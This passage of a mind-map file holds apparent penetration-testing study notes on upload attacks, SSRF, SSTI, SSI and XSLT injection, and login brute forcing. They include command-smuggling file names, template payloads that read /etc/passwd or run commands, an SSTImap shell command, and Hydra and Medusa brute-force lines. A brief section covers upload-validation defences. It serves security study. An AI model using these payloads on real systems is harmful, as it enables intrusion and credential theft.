<node TEXT="Pixel Flood" ID="ID_783717023" CREATED="1797223821490" MODIFIED="1797223822415">
<node TEXT=" create any JPG image file with any image size (e.g. 500x500), and then manually modify its compression data to say it has a size of (0xffff x 0xffff), which results in an image with a perceived size of 4 Gigapixels" ID="ID_333330030" CREATED="1797223856564" MODIFIED="1797223857824"/>
</node>
<node TEXT="uploading an overly large file" ID="ID_1995377663" CREATED="1797223908185" MODIFIED="1797223908820"/>
</node>
</node>
<node TEXT="Other Upload Attacks" ID="ID_89733467" CREATED="1797224844371" MODIFIED="1797224845593">
<node TEXT="Injections in File Name" ID="ID_209242851" CREATED="1797224856807" MODIFIED="1797224857977">
<node TEXT="file$(whoami).jpg / file`whoami`.jpg / file.jpg||whoami" ID="ID_45206134" CREATED="1797227213634" MODIFIED="1797227230030"/>
<node TEXT="&lt;script&gt;alert(window.origin);&lt;/script&gt;.jpg" ID="ID_66756362" CREATED="1797227273648" MODIFIED="1797227276861"/>
<node TEXT="file&apos;;select+sleep(5);--.jpg" ID="ID_906782956" CREATED="1797227284991" MODIFIED="1797227286058"/>
</node>
<node TEXT="Upload Directory Disclosure" ID="ID_1697478258" CREATED="1797227313863" MODIFIED="1797227315685">
<node TEXT="uploading a file with a name that already exists" ID="ID_384337399" CREATED="1797227465181" MODIFIED="1797227466068"/>
<node TEXT="sending two identical requests simultaneously" ID="ID_233913397" CREATED="1797227473315" MODIFIED="1797227473772"/>
<node TEXT="uploading a file with an overly long name" ID="ID_366431736" CREATED="1797227490890" MODIFIED="1797227491491"/>
</node>
<node TEXT="Windows-specific Attacks" ID="ID_1465968538" CREATED="1797227506218" MODIFIED="1797227507006">
<node TEXT=" using reserved characters, such as (|, &lt;, &gt;, *, or ?) to refer to other files" ID="ID_900848618" CREATED="1797227870766" MODIFIED="1797227878007"/>
<node TEXT="use Windows reserved names for the uploaded file name, like (CON, COM1, LPT1, or NUL) to cause error" ID="ID_1020769710" CREATED="1797227903732" MODIFIED="1797227912496"/>
<node TEXT="use a Tilde character (~) to complete the file name" ID="ID_1327928612" CREATED="1797227942718" MODIFIED="1797227946720"/>
</node>
</node>
<node TEXT="Preventing File Upload Vulnerabilities" ID="ID_963534277" CREATED="1797228052596" MODIFIED="1797228053128">
<node TEXT="Extension Validation" ID="ID_1886564485" CREATED="1797230346278" MODIFIED="1797230351924">
<node TEXT="$fileName = basename($_FILES[&quot;uploadFile&quot;][&quot;name&quot;]);&#xa;&#xa;// blacklist test&#xa;if (preg_match(&apos;/^.*\.ph(p|ps|ar|tml)/&apos;, $fileName)) {&#xa;    echo &quot;Only images are allowed&quot;;&#xa;    die();&#xa;}&#xa;&#xa;// whitelist test&#xa;if (!preg_match(&apos;/^.*\.(jpg|jpeg|png|gif)$/&apos;, $fileName)) {&#xa;    echo &quot;Only images are allowed&quot;;&#xa;    die();&#xa;}" ID="ID_29029872" CREATED="1797230352070" MODIFIED="1797230352969"/>
</node>
<node TEXT="Content Validation" ID="ID_1894667676" CREATED="1797230395085" MODIFIED="1797230395678"/>
<node TEXT="Avoid disclosing the uploads directory or providing direct access to the uploaded file" ID="ID_983201930" CREATED="1797230523050" MODIFIED="1797230525232">
<node TEXT="Setting Content-Disposition to attachment instructs the browser to download a file rather than render it inline." ID="ID_689865183" CREATED="1797231278342" MODIFIED="1797231295230"/>
<node TEXT="X-Content-Type-Options: nosniff" ID="ID_1349481914" CREATED="1797231740724" MODIFIED="1797231741387"/>
<node TEXT="randomize the names of the uploaded files in storage and store their &quot;sanitized&quot; original names in a database" ID="ID_129431063" CREATED="1797231767160" MODIFIED="1797231767593"/>
<node TEXT="store the uploaded files in a separate server or container" ID="ID_258137205" CREATED="1797231886956" MODIFIED="1797231887401"/>
<node TEXT=" web servers can be configured to prevent web applications from accessing files outside their restricted directories" ID="ID_1983982652" CREATED="1797231917245" MODIFIED="1797231917691"/>
<node TEXT="disabling specific functions that may be used to execute system commands through the web application" ID="ID_231891459" CREATED="1797231945138" MODIFIED="1797231953451"/>
<node TEXT="disable showing any system or server errors" ID="ID_1625556016" CREATED="1797231971144" MODIFIED="1797231971818"/>
<node TEXT="Limit file size&#xa;Update any used libraries&#xa;Scan uploaded files for malware or malicious strings&#xa;Utilize a Web Application Firewall (WAF) as a secondary layer of protection" ID="ID_1739197175" CREATED="1797231994307" MODIFIED="1797231994713"/>
</node>
</node>
</node>
<node TEXT="Server-side Attacks" FOLDED="true" POSITION="bottom_or_right" ID="ID_244786936" CREATED="1797240992663" MODIFIED="1797240993418">
<edge COLOR="#7c007c"/>
<node TEXT="SSRF" ID="ID_807207849" CREATED="1797306078177" MODIFIED="1797306080727">
<node TEXT="Identification" ID="ID_1476337460" CREATED="1797298583945" MODIFIED="1797306111050">
<node TEXT="Identifying SSRF" ID="ID_1703834685" CREATED="1797300091372" MODIFIED="1797300092731">
<node TEXT="" ID="ID_385365657" CREATED="1797300290723" MODIFIED="1797302717319">
<hook URI="ssrf_identify_3.png" SIZE="0.386349" NAME="ExternalObject"/>
</node>
<node TEXT="nc -lnvp 8000" ID="ID_228113847" CREATED="1797302718134" MODIFIED="1797302718926"/>
</node>
<node TEXT="Enumerating the System" ID="ID_60132618" CREATED="1797302741733" MODIFIED="1797302742618">
<node TEXT="seq 1 10000 &gt; ports.txt" ID="ID_756651482" CREATED="1797302749171" MODIFIED="1797302750936"/>
<node TEXT="ffuf -w ./ports.txt -u http://172.17.0.2/index.php -X POST -H &quot;Content-Type: application/x-www-form-urlencoded&quot; -d &quot;dateserver=http://127.0.0.1:FUZZ/&amp;date=2024-01-01&quot; -fr &quot;Failed to connect to&quot;" ID="ID_538688580" CREATED="1797302763211" MODIFIED="1797302763684"/>
</node>
</node>
<node TEXT="Exploitation" ID="ID_839698005" CREATED="1797306094816" MODIFIED="1797306120069">
<node TEXT="Accessing Restricted Endpoints" ID="ID_179224432" CREATED="1797306544653" MODIFIED="1797306545842">
<node TEXT="ffuf -w /opt/SecLists/Discovery/Web-Content/raft-small-words.txt -u http://172.17.0.2/index.php -X POST -H &quot;Content-Type: application/x-www-form-urlencoded&quot; -d &quot;dateserver=http://dateserver.htb/FUZZ.php&amp;date=2024-01-01&quot; -fr &quot;Server at dateserver.htb Port 80&quot;" ID="ID_1712247439" CREATED="1797306556496" MODIFIED="1797306557685"/>
</node>
<node TEXT="Local File Inclusion (LFI)" ID="ID_1958789559" CREATED="1797306577327" MODIFIED="1797306578087">
<node TEXT="" ID="ID_1044561919" CREATED="1797306605196" MODIFIED="1797306627615">
<hook URI="Screenshot%202026-12-15%20104955.png" SIZE="1.0" NAME="ExternalObject"/>
</node>
</node>
<node TEXT="The gopher Protocol" ID="ID_326483463" CREATED="1797307895433" MODIFIED="1797307895908">
<node TEXT="POST /admin.php HTTP/1.1&#xa;Host: dateserver.htb&#xa;Content-Length: 13&#xa;Content-Type: application/x-www-form-urlencoded&#xa;&#xa;adminpw=admin" ID="ID_1538312345" CREATED="1797308009731" MODIFIED="1797308011474">
<node TEXT="URL-encode all special characters" ID="ID_1893824898" CREATED="1797308024540" MODIFIED="1797308025692"/>
</node>
<node TEXT="gopher://dateserver.htb:80/_POST%20/admin.php%20HTTP%2F1.1%0D%0AHost:%20dateserver.htb%0D%0AContent-Length:%2013%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0A%0D%0Aadminpw%3Dadmin" ID="ID_1469925046" CREATED="1797308035780" MODIFIED="1797308036832"/>
<node TEXT="https://github.com/tarunkant/Gopherus" ID="ID_1607382464" CREATED="1797317704929" MODIFIED="1797317705891">
<node TEXT="python2.7 gopherus.py" ID="ID_852107848" CREATED="1797317742034" MODIFIED="1797317743843"/>
<node TEXT="python2.7 gopherus.py --exploit smtp" ID="ID_1362876789" CREATED="1797317793699" MODIFIED="1797317794407"/>
</node>
</node>
<node TEXT="Blind SSRF" ID="ID_1483396676" CREATED="1797428079647" MODIFIED="1797428081073">
<node TEXT="Used for enumeration" ID="ID_1046193438" CREATED="1797428084041" MODIFIED="1797428091034"/>
</node>
</node>
</node>
<node TEXT="SSTI" ID="ID_1746163876" CREATED="1797473281469" MODIFIED="1797473283557">
<node TEXT="Identification" ID="ID_1765937890" CREATED="1797474494866" MODIFIED="1797474498637">
<node TEXT="${{&lt;%[%&apos;&quot;}}%\." ID="ID_1584012955" CREATED="1797474856586" MODIFIED="1797474858085"/>
<node TEXT="Identifying the Template Engine (đúng lên sai xuống)" ID="ID_475695943" CREATED="1797474956128" MODIFIED="1797476643937">
<node TEXT="" ID="ID_1810372234" CREATED="1797475227489" MODIFIED="1797475235525">
<hook URI="diagram.png" SIZE="0.41666666" NAME="ExternalObject"/>
</node>
</node>
</node>
<node TEXT="Exploitation" ID="ID_347603587" CREATED="1797476676514" MODIFIED="1797476678939">
<node TEXT="Jinja2" ID="ID_1000795882" CREATED="1797476687917" MODIFIED="1797476689455">
<node TEXT="commonly used in Python web frameworks such as Flask or Django" ID="ID_1835348949" CREATED="1797490352448" MODIFIED="1797490353796"/>
<node TEXT="Flask" ID="ID_459624960" CREATED="1797490382756" MODIFIED="1797490383527">
<node TEXT="Information Disclosure" ID="ID_1681532060" CREATED="1797490422212" MODIFIED="1797490424163">
<node TEXT="obtain the web application&apos;s configuration" ID="ID_829684701" CREATED="1797490464117" MODIFIED="1797490465719">
<node TEXT="{{ config.items() }}" ID="ID_1526654682" CREATED="1797490476165" MODIFIED="1797490477252"/>
</node>
<node TEXT="dump all available built-in functions" ID="ID_1135829731" CREATED="1797490986700" MODIFIED="1797490987106">
<node TEXT="{{ self.__init__.__globals__.__builtins__ }}" ID="ID_236892478" CREATED="1797490993999" MODIFIED="1797490995061"/>
</node>
<node TEXT="Local File Inclusion (LFI)" ID="ID_848537958" CREATED="1797491008740" MODIFIED="1797491009741">
<node TEXT="{{ self.__init__.__globals__.__builtins__.open(&quot;/etc/passwd&quot;).read() }}" ID="ID_614734241" CREATED="1797491185590" MODIFIED="1797491224916"/>
</node>
</node>
<node TEXT="Remote Code Execution (RCE)" ID="ID_452145026" CREATED="1797491243565" MODIFIED="1797491244082">
<node TEXT="{{ self.__init__.__globals__.__builtins__.__import__(&apos;os&apos;).popen(&apos;id&apos;).read() }}" ID="ID_1654142997" CREATED="1797491259810" MODIFIED="1797491261188"/>
</node>
</node>
</node>
<node TEXT="Twig" ID="ID_254614711" CREATED="1797491471193" MODIFIED="1797491471995">
<node TEXT="is a template engine for the PHP programming language" ID="ID_646433811" CREATED="1797491493286" MODIFIED="1797491494639"/>
<node TEXT="Information Disclosure" ID="ID_1640625013" CREATED="1797491506051" MODIFIED="1797491506672">
<node TEXT="obtain information about the current template" ID="ID_1338707666" CREATED="1797491526568" MODIFIED="1797491530712">
<node TEXT="{{ _self }}" ID="ID_572563324" CREATED="1797491538297" MODIFIED="1797491539840"/>
</node>
</node>
<node TEXT="Local File Inclusion (LFI)" ID="ID_1143017347" CREATED="1797491553984" MODIFIED="1797491555074">
<node TEXT="{{ &quot;/etc/passwd&quot;|file_excerpt(1,-1) }}" ID="ID_174747589" CREATED="1797491592633" MODIFIED="1797491593852"/>
</node>
<node TEXT="Remote Code Execution (RCE)" ID="ID_1655841266" CREATED="1797491608653" MODIFIED="1797491610399">
<node TEXT="{{ [&apos;id&apos;] | filter(&apos;system&apos;) }}" ID="ID_475874991" CREATED="1797491619929" MODIFIED="1797491621274"/>
</node>
</node>
<node TEXT="https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md" ID="ID_1350603115" CREATED="1797491634078" MODIFIED="1797491635479"/>
<node TEXT="SSTI Tools" ID="ID_42031200" CREATED="1797492201736" MODIFIED="1797492202808">
<node TEXT="SSTImap" ID="ID_1956448962" CREATED="1797492382760" MODIFIED="1797492384150">
<node TEXT="https://github.com/vladko312/SSTImap" ID="ID_670163346" CREATED="1797492395154" MODIFIED="1797492396248"/>
<node TEXT="Installation" ID="ID_335025238" CREATED="1797492396688" MODIFIED="1797492400523">
<node TEXT="git clone https://github.com/vladko312/SSTImap" ID="ID_723653803" CREATED="1797492407658" MODIFIED="1797492409009"/>
<node TEXT="cd SSTImap" ID="ID_366659140" CREATED="1797492414894" MODIFIED="1797492415394"/>
<node TEXT="pip3 install -r requirements.txt" ID="ID_812353465" CREATED="1797492422266" MODIFIED="1797492422857"/>
<node TEXT="python3 sstimap.py" ID="ID_1672090851" CREATED="1797492428083" MODIFIED="1797492428460"/>
</node>
<node TEXT="python3 sstimap.py -u http://172.17.0.2/index.php?name=test" ID="ID_765947126" CREATED="1797492450755" MODIFIED="1797492451738"/>
<node TEXT="download a remote file to local machine" ID="ID_533432693" CREATED="1797492533858" MODIFIED="1797492545635">
<node TEXT="python3 sstimap.py -u http://172.17.0.2/index.php?name=test -D &apos;/etc/passwd&apos; &apos;./passwd&apos;" ID="ID_435708649" CREATED="1797492546447" MODIFIED="1797492547639"/>
</node>
<node TEXT="execute a system command" ID="ID_1645769205" CREATED="1797492567116" MODIFIED="1797492567570">
<node TEXT="python3 sstimap.py -u http://172.17.0.2/index.php?name=test -S id" ID="ID_105141709" CREATED="1797492576886" MODIFIED="1797492578593"/>
</node>
<node TEXT="obtain an interactive shell" ID="ID_1196145879" CREATED="1797492600611" MODIFIED="1797492601536">
<node TEXT="python3 sstimap.py -u http://172.17.0.2/index.php?name=test --os-shell" ID="ID_1082649268" CREATED="1797492608381" MODIFIED="1797492611941"/>
</node>
</node>
</node>
</node>
</node>
<node TEXT="SSI" ID="ID_1613229275" CREATED="1797755074307" MODIFIED="1797755077286">
<node TEXT="SSI Directives" ID="ID_1016279513" CREATED="1797755084882" MODIFIED="1797755086293">
<node TEXT="SSI utilizes directives to add dynamically generated content to a static HTML page" ID="ID_815485533" CREATED="1797755122282" MODIFIED="1797755124884">
<node TEXT="&lt;!--#name param1=&quot;value1&quot; param2=&quot;value&quot; --&gt;" ID="ID_1733011331" CREATED="1797755149571" MODIFIED="1797755151117"/>
</node>
<node TEXT="&lt;!--#printenv --&gt;" ID="ID_703102135" CREATED="1797755167530" MODIFIED="1797755169164">
<node TEXT="prints environment variables" ID="ID_513798726" CREATED="1797755176075" MODIFIED="1797755177197"/>
</node>
<node TEXT="&lt;!--#config errmsg=&quot;Error!&quot; --&gt;" ID="ID_474163291" CREATED="1797817141423" MODIFIED="1797817142274">
<node TEXT="changes the SSI configuration (Example here: errmsg)" ID="ID_822166490" CREATED="1797817163490" MODIFIED="1797817178899"/>
</node>
<node TEXT="&lt;!--#echo var=&quot;DOCUMENT_NAME&quot; var=&quot;DATE_LOCAL&quot; --&gt;" ID="ID_10387532" CREATED="1797817215001" MODIFIED="1797817215724">
<node TEXT="DOCUMENT_NAME: the current file&apos;s name&#xa;DOCUMENT_URI: the current file&apos;s URI&#xa;LAST_MODIFIED: timestamp of the last modification of the current file&#xa;DATE_LOCAL: local server time" ID="ID_708414954" CREATED="1797817224366" MODIFIED="1797817226174"/>
</node>
<node TEXT="&lt;!--#exec cmd=&quot;whoami&quot; --&gt;" ID="ID_1333212357" CREATED="1797817515928" MODIFIED="1797817517230">
<node TEXT="executes the command given in the cmd parameter" ID="ID_760633573" CREATED="1797817526035" MODIFIED="1797817527060"/>
</node>
<node TEXT="&lt;!--#include virtual=&quot;index.html&quot; --&gt;" ID="ID_365846460" CREATED="1797817542560" MODIFIED="1797817544081">
<node TEXT="Includes the file specified in the virtual parameter, only allows for the inclusion of files in the web root directory" ID="ID_260982351" CREATED="1797817553647" MODIFIED="1797817571652"/>
</node>
</node>
<node TEXT="Exploitation" ID="ID_1114722421" CREATED="1797817586641" MODIFIED="1797817590440">
<node TEXT="send payloads above to query" ID="ID_1577279790" CREATED="1797821195941" MODIFIED="1797821206278"/>
</node>
</node>
<node TEXT="XSLT Injection" ID="ID_161535059" CREATED="1797821232746" MODIFIED="1797821233458">
<node TEXT="eXtensible Stylesheet Language Transformation (XSLT) - a language enabling the transformation of XML documents" ID="ID_1958921934" CREATED="1797825018617" MODIFIED="1797825033342">
<node TEXT="&lt;xsl:template&gt;" ID="ID_1555334528" CREATED="1797825820229" MODIFIED="1797825821532"/>
<node TEXT="&lt;xsl:value-of&gt;" ID="ID_1661368175" CREATED="1797825834816" MODIFIED="1797825837877"/>
<node TEXT="&lt;xsl:for-each&gt;" ID="ID_71636334" CREATED="1797825848055" MODIFIED="1797825849576"/>
<node TEXT="&lt;?xml version=&quot;1.0&quot;?&gt;&#xa;&lt;xsl:stylesheet version=&quot;1.0&quot; xmlns:xsl=&quot;http://www.w3.org/1999/XSL/Transform&quot;&gt;&#xa;    &lt;xsl:template match=&quot;/fruits&quot;&gt;&#xa;        Here are all the fruits:&#xa;        &lt;xsl:for-each select=&quot;fruit&quot;&gt;&#xa;            &lt;xsl:value-of select=&quot;name&quot;/&gt; (&lt;xsl:value-of select=&quot;color&quot;/&gt;)&#xa;        &lt;/xsl:for-each&gt;&#xa;    &lt;/xsl:template&gt;&#xa;&lt;/xsl:stylesheet&gt;" ID="ID_131612409" CREATED="1797826010771" MODIFIED="1797826012835">
<node TEXT="&lt;?xml version=&quot;1.0&quot; encoding=&quot;UTF-8&quot;?&gt;&#xa;&lt;fruits&gt;&#xa;    &lt;fruit&gt;&#xa;        &lt;name&gt;Apple&lt;/name&gt;&#xa;        &lt;color&gt;Red&lt;/color&gt;&#xa;        &lt;size&gt;Medium&lt;/size&gt;&#xa;    &lt;/fruit&gt;&#xa;    &lt;fruit&gt;&#xa;        &lt;name&gt;Banana&lt;/name&gt;&#xa;        &lt;color&gt;Yellow&lt;/color&gt;&#xa;        &lt;size&gt;Medium&lt;/size&gt;&#xa;    &lt;/fruit&gt;&#xa;    &lt;fruit&gt;&#xa;        &lt;name&gt;Strawberry&lt;/name&gt;&#xa;        &lt;color&gt;Red&lt;/color&gt;&#xa;        &lt;size&gt;Small&lt;/size&gt;&#xa;    &lt;/fruit&gt;&#xa;&lt;/fruits&gt;" ID="ID_1817314526" CREATED="1797826041842" MODIFIED="1797826044201"/>
</node>
</node>
<node TEXT="Exploitation" ID="ID_1044841763" CREATED="1797834682473" MODIFIED="1797834686212">
<node TEXT="Information Disclosure" ID="ID_1765285280" CREATED="1797834693330" MODIFIED="1797834694592">
<node TEXT="Version: &lt;xsl:value-of select=&quot;system-property(&apos;xsl:version&apos;)&quot; /&gt;&#xa;&lt;br/&gt;&#xa;Vendor: &lt;xsl:value-of select=&quot;system-property(&apos;xsl:vendor&apos;)&quot; /&gt;&#xa;&lt;br/&gt;&#xa;Vendor URL: &lt;xsl:value-of select=&quot;system-property(&apos;xsl:vendor-url&apos;)&quot; /&gt;&#xa;&lt;br/&gt;&#xa;Product Name: &lt;xsl:value-of select=&quot;system-property(&apos;xsl:product-name&apos;)&quot; /&gt;&#xa;&lt;br/&gt;&#xa;Product Version: &lt;xsl:value-of select=&quot;system-property(&apos;xsl:product-version&apos;)&quot; /&gt;" ID="ID_1359826617" CREATED="1797834700670" MODIFIED="1797834702051"/>
</node>
<node TEXT="Local File Inclusion (LFI)" ID="ID_896793812" CREATED="1797834718996" MODIFIED="1797834719573">
<node TEXT="&lt;xsl:value-of select=&quot;unparsed-text(&apos;/etc/passwd&apos;, &apos;utf-8&apos;)&quot; /&gt;" ID="ID_649696722" CREATED="1797834765273" MODIFIED="1797834766684"/>
<node TEXT="&lt;xsl:value-of select=&quot;php:function(&apos;file_get_contents&apos;,&apos;/etc/passwd&apos;)&quot; /&gt;" ID="ID_1071492887" CREATED="1797834787955" MODIFIED="1797834788937"/>
</node>
<node TEXT="Remote Code Execution (RCE)" ID="ID_1740728520" CREATED="1797834805728" MODIFIED="1797834806227">
<node TEXT="&lt;xsl:value-of select=&quot;php:function(&apos;system&apos;,&apos;id&apos;)&quot; /&gt;" ID="ID_782316280" CREATED="1797834812566" MODIFIED="1797834813938"/>
</node>
</node>
</node>
</node>
<node TEXT="Login Brute Forcing" FOLDED="true" POSITION="bottom_or_right" ID="ID_1129974529" CREATED="1797841537240" MODIFIED="1797841538748">
<edge COLOR="#007c7c"/>
<node TEXT="Basics" ID="ID_406089863" CREATED="1797903442222" MODIFIED="1797903451670">
<node TEXT="Possible Combinations = Character Set Size^Password Length" ID="ID_848864004" CREATED="1797903452540" MODIFIED="1797903454628"/>
<node TEXT="Use grep to extract passwords" ID="ID_183149136" CREATED="1798000815445" MODIFIED="1798000827500">
<node TEXT="wget https://raw.githubusercontent.com/danielmiessler/SecLists/refs/heads/master/Passwords/Common-Credentials/darkweb2017_top-10000.txt" ID="ID_460254649" CREATED="1798000837521" MODIFIED="1798000839259"/>
<node TEXT="grep -E &apos;^.{8,}$&apos; darkweb2017_top-10000.txt &gt; darkweb2017-minlength.txt" ID="ID_1312517552" CREATED="1798000850744" MODIFIED="1798000851153"/>
<node TEXT="grep -E &apos;[A-Z]&apos; darkweb2017-minlength.txt &gt; darkweb2017-uppercase.txt" ID="ID_273125860" CREATED="1798000857671" MODIFIED="1798000858136"/>
<node TEXT="grep -E &apos;[a-z]&apos; darkweb2017-uppercase.txt &gt; darkweb2017-lowercase.txt" ID="ID_167886050" CREATED="1798000863549" MODIFIED="1798000863983"/>
<node TEXT="grep -E &apos;[0-9]&apos; darkweb2017-lowercase.txt &gt; darkweb2017-number.txt" ID="ID_1335527297" CREATED="1798000868898" MODIFIED="1798000869591"/>
<node TEXT="wc -l darkweb2017-number.txt" ID="ID_612961920" CREATED="1798000875673" MODIFIED="1798000876286"/>
</node>
<node TEXT="Hydra" ID="ID_923613380" CREATED="1798086321335" MODIFIED="1798086323927">
<node TEXT="HTTP Authentication" ID="ID_393477800" CREATED="1798001275944" MODIFIED="1798001276638">
<node TEXT="Example:" ID="ID_1965836375" CREATED="1798003443781" MODIFIED="1798003449089">
<node TEXT="GET /protected_resource HTTP/1.1&#xa;Host: www.example.com&#xa;Authorization: Basic YWxpY2U6c2VjcmV0MTIz" ID="ID_1292576548" CREATED="1798003449350" MODIFIED="1798003450342"/>
</node>
<node TEXT="Exploiting with Hydra" ID="ID_110911717" CREATED="1798003464379" MODIFIED="1798003473064">
<node TEXT="hydra -l basic-auth-user -P 2023-200_most_used_passwords.txt 127.0.0.1 http-get / -s 81" ID="ID_1498738883" CREATED="1798003492448" MODIFIED="1798003493967">
<node TEXT="-l: username" ID="ID_1990779625" CREATED="1798005443185" MODIFIED="1798005449558"/>
<node TEXT="-s port" ID="ID_441310709" CREATED="1798005450520" MODIFIED="1798005453360"/>
</node>
<node TEXT="hydra -L top-usernames-shortlist.txt -P 2023-200_most_used_passwords.txt 154.57.164.64 http-get / -s 34970" ID="ID_1312931944" CREATED="1798424106662" MODIFIED="1798424107776"/>
</node>
</node>
<node TEXT="Login Forms" ID="ID_667134971" CREATED="1798084459695" MODIFIED="1798084461700">
<node TEXT="hydra [options] target http-post-form &quot;path:params:condition_string&quot;" ID="ID_492833743" CREATED="1798084479827" MODIFIED="1798084481150"/>
<node TEXT=" Condition String" ID="ID_286634176" CREATED="1798084968317" MODIFIED="1798084968860">
<node TEXT="hydra ... http-post-form &quot;/login:user=^USER^&amp;pass=^PASS^:F=Invalid credentials&quot;" ID="ID_885793925" CREATED="1798085537092" MODIFIED="1798085538540"/>
<node TEXT="hydra ... http-post-form &quot;/login:user=^USER^&amp;pass=^PASS^:S=302&quot;" ID="ID_1069537253" CREATED="1798085563487" MODIFIED="1798085564539"/>
<node TEXT="hydra ... http-post-form &quot;/login:user=^USER^&amp;pass=^PASS^:S=Dashboard&quot;" ID="ID_690694150" CREATED="1798085604689" MODIFIED="1798085606212"/>
<node TEXT="hydra -L top-usernames-shortlist.txt -P 2023-200_most_used_passwords.txt -f 154.57.164.82 -s 37715 http-post-form &quot;/:username=^USER^&amp;password=^PASS^:F=Invalid credentials&quot;" ID="ID_4442124" CREATED="1798086192633" MODIFIED="1798086193689"/>
</node>
</node>
</node>
<node TEXT="Medusa" ID="ID_1744912295" CREATED="1798086313681" MODIFIED="1798086317852">
<node TEXT="Installation" ID="ID_532866020" CREATED="1798086350679" MODIFIED="1798086351979">
<node TEXT="starkiller9000000@htb[/htb]$ sudo apt-get -y update&#xa;starkiller9000000@htb[/htb]$ sudo apt-get -y install medusa" ID="ID_174716419" CREATED="1798086359039" MODIFIED="1798086360306"/>
</node>
<node TEXT="Syntax" ID="ID_782051057" CREATED="1798094240295" MODIFIED="1798094245654">
<node TEXT="medusa [target_options] [credential_options] -M module [module_options]" ID="ID_895365122" CREATED="1798094246123" MODIFIED="1798094247055">
<node TEXT="-u USERNAME or -U FILE" ID="ID_587677511" CREATED="1798094258881" MODIFIED="1798094265634"/>
<node TEXT="-p PASSWORD or -P FILE" ID="ID_1405157261" CREATED="1798094282738" MODIFIED="1798094283865"/>
<node TEXT="-h HOST or -H FILE" ID="ID_377321884" CREATED="1798094476743" MODIFIED="1798094477896"/>
<node TEXT="-M MODULE" ID="ID_272238421" CREATED="1798094292887" MODIFIED="1798094293421">
<node TEXT="FTP" ID="ID_771899921" CREATED="1798094493816" MODIFIED="1798094497556">
<node TEXT="medusa -M ftp -h 192.168.1.100 -u admin -P passwords.txt" ID="ID_801301330" CREATED="1798094497974" MODIFIED="1798094499228"/>
</node>
<node TEXT="HTTP" ID="ID_260524535" CREATED="1798094514587" MODIFIED="1798094516523">
<node TEXT="medusa -M http -h www.example.com -U users.txt -P passwords.txt -m DIR:/login.php -m FORM:username=^USER^&amp;password=^PASS^" ID="ID_862395953" CREATED="1798094516720" MODIFIED="1798094517815"/>
<node TEXT="medusa -H web_servers.txt -U usernames.txt -P passwords.txt -M http -m GET" ID="ID_478380186" CREATED="1798094769928" MODIFIED="1798094777251"/>
</node>
<node TEXT="IMAP" ID="ID_287149262" CREATED="1798094527937" MODIFIED="1798094529516">
<node TEXT="medusa -M imap -h mail.example.com -U users.txt -P passwords.txt" ID="ID_1611755502" CREATED="1798094529653" MODIFIED="1798094530862"/>
</node>
<node TEXT="MySQL" ID="ID_42485783" CREATED="1798094546201" MODIFIED="1798094548515">
<node TEXT="medusa -M mysql -h 192.168.1.100 -u root -P passwords.txt" ID="ID_1349967925" CREATED="1798094548719" MODIFIED="1798094550052"/>
</node>
<node TEXT="POP3" ID="ID_106447075" CREATED="1798094560827" MODIFIED="1798094563121">
<node TEXT="medusa -M pop3 -h mail.example.com -U users.txt -P passwords.txt" ID="ID_1830316241" CREATED="1798094563436" MODIFIED="1798094564271"/>
</node>
<node TEXT="RDP" ID="ID_337589867" CREATED="1798094576550" MODIFIED="1798094577932">
<node TEXT="medusa -M rdp -h 192.168.1.100 -u admin -P passwords.txt" ID="ID_1387016675" CREATED="1798094578103" MODIFIED="1798094579070"/>
</node>
<node TEXT="SSHv2" ID="ID_462922847" CREATED="1798094590114" MODIFIED="1798094597657">
<node TEXT="medusa -M ssh -h 192.168.1.100 -u root -P passwords.txt" ID="ID_1916442652" CREATED="1798094598155" MODIFIED="1798094599457"/>
</node>
<node TEXT="Version Control System" ID="ID_1805624190" CREATED="1798094630670" MODIFIED="1798094632582">
<node TEXT="medusa -M svn -h 192.168.1.100 -u admin -P passwords.txt" ID="ID_392431326" CREATED="1798094650590" MODIFIED="1798094653408"/>
</node>
<node TEXT="Telnet" ID="ID_1388623254" CREATED="1798094663352" MODIFIED="1798094665027">
<node TEXT="medusa -M telnet -h 192.168.1.100 -u admin -P passwords.txt" ID="ID_848662615" CREATED="1798094665363" MODIFIED="1798094666613"/>
</node>
<node TEXT="VNC" ID="ID_795751774" CREATED="1798094680872" MODIFIED="1798094682204">
<node TEXT="medusa -M vnc -h 192.168.1.100 -P passwords.txt" ID="ID_1111698329" CREATED="1798094682401" MODIFIED="1798094683198"/>
</node>
<node TEXT="Web Form" ID="ID_381941292" CREATED="1798094690763" MODIFIED="1798094694942">
<node TEXT="medusa -M web-form -h www.example.com -U users.txt -P passwords.txt -m FORM:&quot;username=^USER^&amp;password=^PASS^:F=Invalid&quot;" ID="ID_323783518" CREATED="1798094695180" MODIFIED="1798094696588"/>
</node>
</node>
<node TEXT="-m &quot;MODULE_OPTION&quot;" ID="ID_1955196359" CREATED="1798094304483" MODIFIED="1798094305300">
<node TEXT="medusa -M http -m &quot;POST /login.php HTTP/1.1\r\nContent-Length: 30\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nusername=^USER^&amp;password=^PASS^&quot; ..." ID="ID_473059946" CREATED="1798094325370" MODIFIED="1798094327117"/>
</node>
<node TEXT="-t TASKS" ID="ID_1372428342" CREATED="1798094341549" MODIFIED="1798094342440">
<node TEXT="Define the number of parallel login attempts to run" ID="ID_40234290" CREATED="1798094352199" MODIFIED="1798094353431"/>
</node>
<node TEXT="-f or -F" ID="ID_250316084" CREATED="1798094364281" MODIFIED="1798094365248">
<node TEXT="Stop the attack after the first successful login is found, either on the current host (-f) or any host (-F)" ID="ID_1433204958" CREATED="1798094381215" MODIFIED="1798094382532"/>
</node>
<node TEXT="-n PORT" ID="ID_1909996015" CREATED="1798094392246" MODIFIED="1798094392835"/>
<node TEXT="-v LEVEL" ID="ID_1175628988" CREATED="1798094405606" MODIFIED="1798094406642">
<node TEXT="Output Verbosity level (up to 6)" ID="ID_1008614644" CREATED="1798094407090" MODIFIED="1798094435503"/>
</node>
<node TEXT="Testing for Empty or Default Passwords" ID="ID_97572346" CREATED="1798097451403" MODIFIED="1798097453680">
<node TEXT="medusa -h 10.0.0.5 -U usernames.txt -e ns -M service_name" ID="ID_1743378501" CREATED="1798097757018" MODIFIED="1798097758892">
<node TEXT="-e n" ID="ID_1553082042" CREATED="1798097904402" MODIFIED="1798097906681">
<node TEXT="empty passwords" ID="ID_676692051" CREATED="1798097915598" MODIFIED="1798097916783"/>
</node>
<node TEXT="-e s" ID="ID_1768012295" CREATED="1798097928015" MODIFIED="1798097928713">
